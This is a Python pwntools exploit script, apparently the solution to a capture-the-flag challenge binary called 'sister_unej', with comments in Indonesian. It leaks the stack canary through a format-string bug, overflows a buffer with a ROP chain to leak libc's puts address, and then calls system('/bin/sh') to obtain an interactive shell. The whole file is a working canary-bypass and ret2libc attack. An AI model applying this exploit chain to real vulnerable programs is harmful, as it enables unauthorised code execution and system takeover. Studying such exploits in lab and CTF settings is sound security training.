import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'sister_unej')

from pwn import *

context.binary = elf = ELF(_BIN)
context.log_level = 'info'

p = process(_BIN)

libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

# =========================================================
# STAGE 1: LEAK STACK CANARY VIA FORMAT STRING BUG
# =========================================================
log.info("--- STAGE 1: LEAKING STACK CANARY ---")

# Catatan: Offset format string %15$p / %19$p bervariasi tergantung kompilator/OS.
# Di x86_64 Ubuntu, Canary biasanya ada di offset %15$p, %17$p, atau %19$p.
# Canary x86_64 selalu berakhiran byte '00' (contoh: 0xa1b2c3d4e5f60000).
payload_leak = b"%15$p"

p.sendlineafter(b"Kirim pesan singkat untuk Dosen Wali: ", payload_leak)

p.recvuntil(b"[SISTER] Pesan terkirim: ")
leak_raw = p.recvline().strip()

canary_leak = int(leak_raw, 16)
log.success(f"Leaked Stack Canary: {hex(canary_leak)}")

# =========================================================
# STAGE 2: BYPASS CANARY & BUFFER OVERFLOW (RET2LIBC)
# =========================================================
log.info("--- STAGE 2: OVERFLOW & RET2LIBC / ROP ---")

rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]

# Layout Memory Stack di x86_64:
# [ Buffer (32 byte) ] + [ Alignment Padding (8 byte) ] = 40 byte offset ke Canary
offset_to_canary = 40

# Susun payload yang menyisipkan Canary asli kembali ke posisinya
payload_bof = flat(
    b'A' * offset_to_canary,
    canary_leak,            # <--- CANARY DI-RESTORE DI SINI! (Anti-crash)
    b'B' * 8,                # Saved RBP (Dummy)
    ret_gadget,             # Stack alignment fix
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.symbols['main']    # Loop back to main
)

p.sendlineafter(b"Inputkan data KRS: ", payload_bof)

p.recvuntil(b"[SISTER] Data KRS berhasil diperbarui!\n")

# Ambil output leak libc & selesaikan seperti Ret2libc biasa
leak_puts = u64(p.recvline().strip().ljust(8, b'\x00'))

base_addr = leak_puts - libc.symbols['puts']
system_addr = base_addr + libc.symbols['system']
binsh_addr = base_addr + 0x1cc42f

log.success(f"Leaked puts() @ {hex(leak_puts)}")
log.success(f"Calculating base_addr @ {hex(base_addr)}")
log.success(f"Calculating system() @ {hex(system_addr)}")

p.sendlineafter(b"Kirim pesan singkat untuk Dosen Wali: ", b"A")

payload_binsh = flat(
    b'A' * offset_to_canary,
    canary_leak,            # <--- CANARY DI-RESTORE DI SINI! (Anti-crash)
    b'B' * 8,                # Saved RBP (Dummy)
    #ret_gadget,             # Stack alignment fix
    pop_rdi,
    binsh_addr,
    system_addr
)

p.sendlineafter(b"Inputkan data KRS: ", payload_binsh)

p.interactive()
